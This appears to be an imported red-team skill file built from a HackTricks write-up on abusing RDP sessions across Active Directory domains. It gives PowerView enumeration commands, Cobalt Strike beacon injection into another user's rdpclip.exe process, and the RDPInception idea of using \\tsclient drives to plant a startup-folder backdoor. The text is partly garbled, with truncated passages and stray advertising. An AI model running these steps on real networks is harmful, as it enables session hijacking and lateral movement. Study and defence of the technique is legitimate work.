---
id: challenge-rdp-sessions-abuse-11a753
name: RDP Sessions Abuse
description: If the external group has RDP access to any computer in the current domain, an attacker could compromise that computer and wait for him. Once that user has accessed via RDP, the attacker can pivot to that users session and abuse its permissions in the external domain. Check other ways to steal sessions with other tools in this page.
category: misc
triggers: [rdp sessions abuse, general, unknown, rdp, sessions, abuse]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-ea1fb3eea848
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [bloodhound]
---
# RDP Sessions Abuse

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-ea1fb3eea848.json` (`TECH-6337DDDBBDA64BD0`)
**Source validation:** `imported`

## When to use

- RDP Sessions Abuse
- general
- Unknown

## Steps

### 1. RDP Process Injection

If the external group has RDP access to any computer in the current domain, an attacker could compromise that computer and wait for him. Once that user has accessed via RDP, the attacker can pivot to that users session and abuse its permissions in the external domain. Check other ways to steal sessions with other tools in this page.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## lets find where they could access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

### 2. RDPInception

If a user access via RDP into a machine where an attacker is waiting for him, the attacker will be able to inject a beacon in the RDP session of the user and if the victim mounted his drive when accessing via RDP, the attacker could access it. In this case you could just compromise the victims original computer by writing a backdoor in the statup folder. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your com

**Expected:** # Wait til someone logs in: net logons Logged on users at \\localhost: EXT\super.admin # With cobalt strike you could just inject a beacon inside of the RDP process beacon> ps PID PPID Name Arch Session User --- ---- ---- ---- ------- ----- ... 4960 1012 rdpclip.exe x64 3 EXT\super.admin beacon> inject 4960 x64 tcp-local # There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP. ## \\tsclient\c is the C: drive on the origin machine of the RDP sess

## Placeholders to review

`RDP`, `EXT`, `PID`, `PPID`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
